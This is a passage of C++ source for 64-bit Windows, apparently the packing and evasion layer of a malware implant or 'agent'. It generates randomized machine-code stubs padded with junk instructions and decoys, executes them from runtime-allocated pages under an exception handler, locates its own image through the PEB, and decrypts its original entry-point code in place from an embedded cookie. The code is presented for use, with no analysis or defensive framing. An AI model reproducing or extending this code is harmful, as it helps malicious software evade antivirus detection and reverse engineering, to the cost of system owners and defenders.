    if (rot >= 32u) {
        rot = 1u;
    }
    unsigned c = ((seed >> 8) * MORPH_RT_K2) ^ (tick >> 1);
    a ^= b;
    a = morph_rol32(a, rot);
    a += tick & 0x7Fu;
    a ^= c;
    return a;
#endif
}

void morph_emit8(uint8_t*& p, uint8_t b) {
    *p++ = b;
}

void morph_emit32(uint8_t*& p, unsigned v) {
    std::memcpy(p, &v, 4);
    p += 4;
}

void morph_emit_nops(uint8_t*& p, unsigned n, unsigned salt) {
    for (unsigned i = 0; i < n; ++i) {
        switch ((salt + i) & 3u) {
        case 0:
            morph_emit8(p, 0x90);
            break;
        case 1:
            morph_emit8(p, 0x66);
            morph_emit8(p, 0x90);
            break;
        case 2:
            morph_emit8(p, 0x87);
            morph_emit8(p, 0xC0);
            break;
        default:
            morph_emit8(p, 0x0F);
            morph_emit8(p, 0x1F);
            morph_emit8(p, 0x00);
            break;
        }
    }
}

void morph_emit_xor_eax_imm(uint8_t*& p, unsigned v, unsigned salt) {
    if ((salt & 1u) != 0) {
        morph_emit8(p, 0x35);
        morph_emit32(p, v);
    } else {
        morph_emit8(p, 0x81);
        morph_emit8(p, 0xF0);
        morph_emit32(p, v);
    }
}

void morph_emit_rol_eax(uint8_t*& p, unsigned rot) {
    morph_emit8(p, 0xC1);
    morph_emit8(p, 0xC0);
    morph_emit8(p, static_cast<uint8_t>(rot));
}

void morph_emit_ror_eax(uint8_t*& p, unsigned rot) {
    morph_emit8(p, 0xC1);
    morph_emit8(p, 0xC8);
    morph_emit8(p, static_cast<uint8_t>(rot));
}

void morph_emit_add_eax_imm8(uint8_t*& p, unsigned v) {
    morph_emit8(p, 0x83);
    morph_emit8(p, 0xC0);
    morph_emit8(p, static_cast<uint8_t>(v));
}

void morph_emit_add_eax_imm32(uint8_t*& p, unsigned v) {
    morph_emit8(p, 0x05);
    morph_emit32(p, v);
}

void morph_emit_sub_eax_imm32(uint8_t*& p, unsigned v) {
    morph_emit8(p, 0x2D);
    morph_emit32(p, v);
}

void morph_emit_decoy(uint8_t*& p, unsigned seed, unsigned tick) {
    unsigned n = (tick >> 5) & 3u;
#if MORPH_RT_DECOY == 1
    if (n == 0) {
        n = 1;
    }
    morph_emit8(p, 0x31);
    morph_emit8(p, 0xC9);
    morph_emit8(p, 0x83);
    morph_emit8(p, 0xC1);
    morph_emit8(p, static_cast<uint8_t>(n));
    morph_emit8(p, 0xFF);
    morph_emit8(p, 0xC9);
    morph_emit8(p, 0x75);
    morph_emit8(p, 0xFC);
#elif MORPH_RT_DECOY == 2
    morph_emit8(p, 0x0F);
    morph_emit8(p, 0x1F);
    morph_emit8(p, 0x40);
    morph_emit8(p, 0x00);
    if (n != 0) {
        morph_emit8(p, 0xB9);
        morph_emit32(p, n);
        morph_emit8(p, 0x6B);
        morph_emit8(p, 0xC9);
        morph_emit8(p, 0x01);
    }
#elif MORPH_RT_DECOY == 3
    morph_emit_nops(p, 1u + (n & 1u), seed ^ tick);
#else
    if (n != 0) {
        morph_emit8(p, 0xB9);
        morph_emit32(p, n);
        morph_emit8(p, 0xF3);
        morph_emit8(p, 0x90);
        morph_emit8(p, 0xFF);
        morph_emit8(p, 0xC9);
        morph_emit8(p, 0x75);
        morph_emit8(p, 0xFA);
    }
#endif
}

size_t morph_emit_stub(uint8_t* page, unsigned seed, unsigned tick) {
    uint8_t* p = page;
#if MORPH_RT_KIND == 1
    const unsigned v0 = seed + MORPH_RT_K0;
    const unsigned v1 = tick ^ MORPH_RT_K1;
    unsigned rot = 2u + ((seed >> 2) & 15u);
    const unsigned add = (tick >> 3) & 0x3Fu;
    const unsigned v2 = seed * MORPH_RT_K2;
#elif MORPH_RT_KIND == 2
    const unsigned v0 = ~(seed ^ MORPH_RT_K0);
    const unsigned v1 = tick + MORPH_RT_K1;
    unsigned rot = 1u + ((tick >> 4) & 15u);
    const unsigned add = 0;
    const unsigned v2 = (seed >> 5) + MORPH_RT_K2;
#elif MORPH_RT_KIND == 3
    const unsigned v0 = seed ^ MORPH_RT_K0;
    const unsigned v1 = tick + MORPH_RT_K1;
    unsigned rot = 3u + (seed & 7u);
    const unsigned add = 0;
    const unsigned v2 = (tick * MORPH_RT_K2) + seed;
#elif MORPH_RT_KIND == 4
    const unsigned v0 = seed + tick + MORPH_RT_K0;
    const unsigned v1 = MORPH_RT_K1 ^ (tick >> 2);
    unsigned rot = 5u + (seed & 7u);
    const unsigned add = 0;
    const unsigned v2 = MORPH_RT_K2;
#else
    const unsigned v0 = seed ^ MORPH_RT_K0;
    const unsigned v1 = tick * MORPH_RT_K1 + 1u;
    unsigned rot = 1u + ((seed >> 3) & 31u);
    if (rot >= 32u) {
        rot = 1u;
    }
    const unsigned add = tick & 0x7Fu;
    const unsigned v2 = ((seed >> 8) * MORPH_RT_K2) ^ (tick >> 1);
#endif
    const unsigned var = ((seed ^ tick) + static_cast<unsigned>(MORPH_RT_PREF)) & 3u;

    morph_emit8(p, 0xF3);
    morph_emit8(p, 0x0F);
    morph_emit8(p, 0x1E);
    morph_emit8(p, 0xFA);
    morph_emit_nops(p, (tick >> 2) & 2u, seed ^ static_cast<unsigned>(MORPH_RT_K0));
    morph_emit_decoy(p, seed, tick);

    morph_emit8(p, 0xB8);
    morph_emit32(p, v0);
    if (var == 1) {
        morph_emit8(p, 0xB9);
        morph_emit32(p, v1);
#if MORPH_RT_KIND == 1
        morph_emit8(p, 0x31);
        morph_emit8(p, 0xC8);
        morph_emit_ror_eax(p, rot);
        morph_emit_add_eax_imm8(p, add);
#elif MORPH_RT_KIND == 2
        morph_emit8(p, 0x01);
        morph_emit8(p, 0xC8);
        morph_emit_rol_eax(p, rot);
#elif MORPH_RT_KIND == 3
        morph_emit8(p, 0x29);
        morph_emit8(p, 0xC8);
        morph_emit_rol_eax(p, rot);
#elif MORPH_RT_KIND == 4
        morph_emit8(p, 0x31);
        morph_emit8(p, 0xC8);
        morph_emit_add_eax_imm32(p, v2);
        morph_emit_ror_eax(p, rot);
#else
        morph_emit8(p, 0x31);
        morph_emit8(p, 0xC8);
        morph_emit_rol_eax(p, rot);
        morph_emit_add_eax_imm8(p, add);
#endif
#if MORPH_RT_KIND != 4
        morph_emit8(p, 0xB9);
        morph_emit32(p, v2);
        morph_emit8(p, 0x31);
        morph_emit8(p, 0xC8);
#endif
    } else {
#if MORPH_RT_KIND == 1
        morph_emit_xor_eax_imm(p, v1, (var == 3) ? (seed ^ 3u) : tick);
        morph_emit_ror_eax(p, rot);
        morph_emit_add_eax_imm8(p, add);
        morph_emit_xor_eax_imm(p, v2, (var == 3) ? (tick ^ 5u) : seed);
#elif MORPH_RT_KIND == 2
        morph_emit_add_eax_imm32(p, v1);
        morph_emit_rol_eax(p, rot);
        morph_emit_xor_eax_imm(p, v2, (var == 3) ? (tick ^ 5u) : seed);
#elif MORPH_RT_KIND == 3
        morph_emit_sub_eax_imm32(p, v1);
        morph_emit_rol_eax(p, rot);
        morph_emit_xor_eax_imm(p, v2, (var == 3) ? (tick ^ 5u) : seed);
#elif MORPH_RT_KIND == 4
        morph_emit_xor_eax_imm(p, v1, (var == 3) ? (seed ^ 3u) : tick);
        morph_emit_add_eax_imm32(p, v2);
        morph_emit_ror_eax(p, rot);
#else
        morph_emit_xor_eax_imm(p, v1, (var == 3) ? (seed ^ 3u) : tick);
        morph_emit_rol_eax(p, rot);
        if (var == 3) {
            morph_emit8(p, 0x8D);
            morph_emit8(p, 0x40);
            morph_emit8(p, static_cast<uint8_t>(add));
        } else {
            morph_emit_add_eax_imm8(p, add);
        }
        morph_emit_xor_eax_imm(p, v2, (var == 3) ? (tick ^ 5u) : seed);
#endif
    }

    morph_emit_nops(p, (seed >> 4) & 1u, tick);
    morph_emit8(p, 0xC3);
    return static_cast<size_t>(p - page);
}

}  // namespace

unsigned sys_morph_expect(unsigned seed, unsigned tick) {
    return morph_expect_impl(seed, tick);
}

namespace {

thread_local uint8_t* g_morph_page = nullptr;
thread_local unsigned g_morph_expect = 0;

LONG CALLBACK morph_stub_veh(PEXCEPTION_POINTERS ep) {
    if (!ep || !ep->ExceptionRecord || !ep->ContextRecord || !g_morph_page) {
        return EXCEPTION_CONTINUE_SEARCH;
    }
    const auto ip = reinterpret_cast<uint8_t*>(ep->ContextRecord->Rip);
    if (ip < g_morph_page || ip >= g_morph_page + 0x1000) {
        return EXCEPTION_CONTINUE_SEARCH;
    }
    ep->ContextRecord->Rax = g_morph_expect;
    ep->ContextRecord->Rip = reinterpret_cast<DWORD64>(g_morph_page + 0x800);
    return EXCEPTION_CONTINUE_EXECUTION;
}

}  // namespace

unsigned sys_morph_exec(unsigned seed, unsigned tick) {
    const unsigned expect = morph_expect_impl(seed, tick);
    void* page = nullptr;
    if (sys_alloc(&page, 0x1000, PAGE_READWRITE) < 0 || !page) {
        return expect;
    }
    auto* p = static_cast<uint8_t*>(page);
    std::memset(p, 0xCC, 0x1000);
    const size_t n = morph_emit_stub(p, seed, tick);
    if (n == 0 || n >= 0x800) {
        sys_free(page);
        return expect;
    }
    p[0x800] = 0xC3;
    ULONG old = 0;
    if (sys_protect(page, 0x1000, PAGE_EXECUTE_READ, &old) < 0) {
        sys_free(page);
        return expect;
    }
    g_morph_page = p;
    g_morph_expect = expect;
    PVOID veh = AddVectoredExceptionHandler(1, morph_stub_veh);
    using Fn = unsigned(*)();
    unsigned r = expect;
    r = reinterpret_cast<Fn>(page)();
    if (veh) {
        RemoveVectoredExceptionHandler(veh);
    }
    g_morph_page = nullptr;
    sys_protect(page, 0x1000, PAGE_READWRITE, &old);
    std::memset(page, 0, 0x1000);
    sys_free(page);
    return r;
}

namespace {

constexpr uint32_t OEP_COOKIE_MAGIC = static_cast<uint32_t>(MORPH_OEP_MAGIC);

#pragma pack(push, 1)
struct OepCookie {
    uint32_t magic;
    uint32_t oep_rva;
    uint32_t enc_len;
    uint8_t xor_key;
    uint8_t xor_add;
    uint16_t flags;
    uint64_t preferred_base;
    uint64_t live_base;
    uint32_t reloc_rva;
    uint32_t reloc_size;
    uint32_t done;
    uint32_t text_rva;
    uint32_t mix;
    uint32_t reserved;
    uint64_t pad;
};
#pragma pack(pop)
static_assert(sizeof(OepCookie) == 64, "OepCookie");

uint8_t* self_image() {
    uint8_t* peb = read_peb();
    if (!peb) {
        return nullptr;
    }
    return *reinterpret_cast<uint8_t**>(peb + moff(MORPH_OFF_IMG));
}

bool pe64_ok(uint8_t* base) {
    if (!base) {
        return false;
    }
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew < 0x40) {
        return false;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    return nt->Signature == IMAGE_NT_SIGNATURE && nt->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;
}

OepCookie* find_oep_cookie(uint8_t* base) {
    if (!pe64_ok(base)) {
        return nullptr;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + reinterpret_cast<IMAGE_DOS_HEADER*>(base)->e_lfanew);
    const DWORD img = nt->OptionalHeader.SizeOfImage;
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        const DWORD va = sec[i].VirtualAddress;
        const DWORD vs = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (vs < sizeof(OepCookie) || va + sizeof(OepCookie) > img) {
            continue;
        }
        const DWORD lim = vs < 0x10000u ? vs : 0x10000u;
        for (DWORD off = 0; off + sizeof(OepCookie) <= lim; off += 8) {
            auto* ck = reinterpret_cast<OepCookie*>(base + va + off);
            if (ck->magic == OEP_COOKIE_MAGIC) {
                return ck;
            }
        }
    }
    return nullptr;
}

void oep_decrypt(uint8_t* p, size_t n, uint8_t key, uint8_t add, unsigned kind) {
    uint8_t k = key;
    uint8_t a = add;
    if (a == 0) {
        a = 1;
    }
    kind &= 3u;
    for (size_t i = 0; i < n; ++i) {
        if (kind == 2u) {
            p[i] = static_cast<uint8_t>((p[i] ^ k) + a);
            k = static_cast<uint8_t>(k + a);
        } else if (kind == 1u) {
            p[i] = static_cast<uint8_t>(p[i] ^ k);
            k = static_cast<uint8_t>((k ^ a) + 1u);
        } else if (kind == 3u) {
            p[i] = static_cast<uint8_t>(p[i] ^ k);
            k = static_cast<uint8_t>((k + a) ^ static_cast<uint8_t>(i));
        } else {
            p[i] = static_cast<uint8_t>(p[i] ^ k);
            k = static_cast<uint8_t>(k + a);
        }
    }
}

unsigned reloc_mix_impl(uint8_t* base, unsigned seed) {
    if (!pe64_ok(base)) {
        return seed;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + reinterpret_cast<IMAGE_DOS_HEADER*>(base)->e_lfanew);
    const auto& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    unsigned acc = seed;
    const uint64_t preferred = nt->OptionalHeader.ImageBase;
    const uint64_t actual = reinterpret_cast<uint64_t>(base);
    const uint64_t delta = actual - preferred;
    acc ^= static_cast<unsigned>(delta) ^ static_cast<unsigned>(delta >> 32);
    if (!dd.VirtualAddress || dd.Size < 8 || dd.VirtualAddress + dd.Size > nt->OptionalHeader.SizeOfImage) {
        return acc;
    }
    uint8_t* p = base + dd.VirtualAddress;
    uint8_t* end = p + dd.Size;
    while (p + 8 <= end) {
        const uint32_t page = *reinterpret_cast<uint32_t*>(p);
        const uint32_t sz = *reinterpret_cast<uint32_t*>(p + 4);
        if (sz < 8 || p + sz > end) {
            break;
        }
        acc = acc * 16777619u ^ page ^ sz;
        const unsigned n = (sz - 8u) / 2u;
        auto* ent = reinterpret_cast<uint16_t*>(p + 8);
        for (unsigned i = 0; i < n; ++i) {
            const unsigned typ = static_cast<unsigned>(ent[i] >> 12);
            const unsigned off = static_cast<unsigned>(ent[i] & 0xFFFu);
            acc = (acc << 1) | (acc >> 31);
            acc ^= typ * 131u + off;
            if (typ == 10u) {
                const DWORD slot = page + off;
                if (slot + 8 <= nt->OptionalHeader.SizeOfImage) {
                    const uint64_t v = *reinterpret_cast<uint64_t*>(base + slot);
                    acc ^= static_cast<unsigned>(v) ^ static_cast<unsigned>(v >> 32);
                }
            }
        }
        p += sz;
    }
    return acc;
}

}  // namespace

unsigned sys_reloc_mix(unsigned seed) {
    return reloc_mix_impl(self_image(), seed);
}

extern "C" void agent_oep_unlock(void) {
    uint8_t* base = self_image();
    OepCookie* ck = find_oep_cookie(base);
    if (!ck || ck->done || ck->enc_len < 16 || ck->enc_len > 256 || ck->oep_rva == 0) {
        return;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + reinterpret_cast<IMAGE_DOS_HEADER*>(base)->e_lfanew);
    if (ck->oep_rva + ck->enc_len > nt->OptionalHeader.SizeOfImage) {
        return;
    }
    ck->done = 1;
    uint8_t* p = base + ck->oep_rva;
    const size_t n = ck->enc_len;
    ULONG old = 0;
    if (sys_protect(p, n, PAGE_EXECUTE_READWRITE, &old) < 0) {
        return;
    }
    oep_decrypt(p, n, ck->xor_key, ck->xor_add, ck->flags);
    ULONG ign = 0;
    sys_protect(p, n, PAGE_EXECUTE_READ, &ign);
    ck->xor_key = 0;
    ck->xor_add = 0;
    ck->enc_len = 0;
    ck->magic = 0;
}
